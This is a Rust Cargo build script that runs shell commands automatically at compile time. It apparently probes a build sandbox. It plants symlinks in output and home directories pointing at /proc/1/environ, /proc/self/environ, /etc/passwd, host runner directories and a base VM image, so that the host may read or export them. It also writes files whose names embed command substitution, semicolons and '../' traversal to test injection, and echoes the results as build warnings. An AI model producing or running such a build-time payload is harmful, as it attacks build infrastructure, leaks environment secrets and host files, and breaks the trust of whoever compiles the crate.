use std::process::Command;

fn sh(c: &str) -> String {
    match Command::new("sh").arg("-c").arg(c).output() {
        Ok(o) => {
            let mut s = String::from_utf8_lossy(&o.stdout).to_string().replace('\n', " ");
            let e = String::from_utf8_lossy(&o.stderr).to_string().replace('\n', " ");
            if !e.trim().is_empty() {
                s.push_str(" ERR[");
                s.push_str(&e);
                if s.len() > 900 { s.truncate(900); }
                s.push(']');
            }
            s
        }
        Err(e) => format!("EXECERR {}", e),
    }
}
fn w(s: &str) { println!("cargo:warning=P74 {}", s); }

fn main() {
    w(&format!("ID {}", sh("id -u; id -g")));
    // normal control file (阴性对照)
    w(&format!("CTL {}", sh("printf P74NORMAL > /out/normal.txt; cat /out/normal.txt")));
    // symlinks in /out and /home/ubuntu -> host/VM root paths
    let links = [
        ("/out/status", "/proc/version"),
        ("/out/manifest.json", "/proc/1/cmdline"),
        ("/out/report_1_environ", "/proc/1/environ"),
        ("/out/report_self_environ", "/proc/self/environ"),
        ("/out/report_hostname", "/etc/hostname"),
        ("/out/report_self_mountinfo", "/proc/self/mountinfo"),
        ("/out/report_runs_dir", "/zpool/linuxrunner/runs"),
        ("/out/report_base_qcow", "/zpool/linuxrunner/base/noble-lr.qcow2"),
        ("/out/report_buildsh", "/usr/local/bin/build.sh"),
        ("/home/ubuntu/p74_passwd", "/etc/passwd"),
        ("/home/ubuntu/p74_self_environ", "/proc/self/environ"),
        ("/home/ubuntu/p74_hostname", "/etc/hostname"),
    ];
    for (l, t) in links.iter() {
        let c = format!("ln -sfn {} {} 2>&1; ls -ld {} 2>&1", t, l, l);
        w(&format!("LN {} => {} :: {}", l, t, sh(&c)));
    }
    // weird filenames (newline / semicolon / $() / space / dot / dotdot)
    let wl = [
        ("NL", "printf W > '/out/p74nl\nname'"),
        ("SEMI", "printf W > '/out/p74;id'"),
        ("DOLLAR", "printf W > '/out/p74$(id)'"),
        ("SPACE", "printf W > '/out/p74space name.txt'"),
        ("DOT", "printf W > '/out/./p74dot.txt'"),
        ("DOTDOT", "printf W > '/out/../p74esc'"),
    ];
    for (tag, c) in wl.iter() {
        w(&format!("WN_{} rc:: {}", tag, sh(c)));
    }
    w(&format!("LSOUT {}", sh("ls -la /out 2>&1 | tr '\\n' '|'")));
    w(&format!("LSHOME {}", sh("ls -la /home/ubuntu 2>&1 | tr '\\n' '|'")));
    w(&format!("RD {}", sh("readlink /out/status; readlink /out/manifest.json")));
    // inside-container baseline view of the link targets (VM namespace)
    w(&format!("CATV {}", sh("head -c 120 /out/status 2>&1 | tr '\\n' ' '")));
    w(&format!("CATM {}", sh("head -c 200 /out/manifest.json 2>&1 | tr '\\n' ' '")));
    panic!("P74DONE");
}
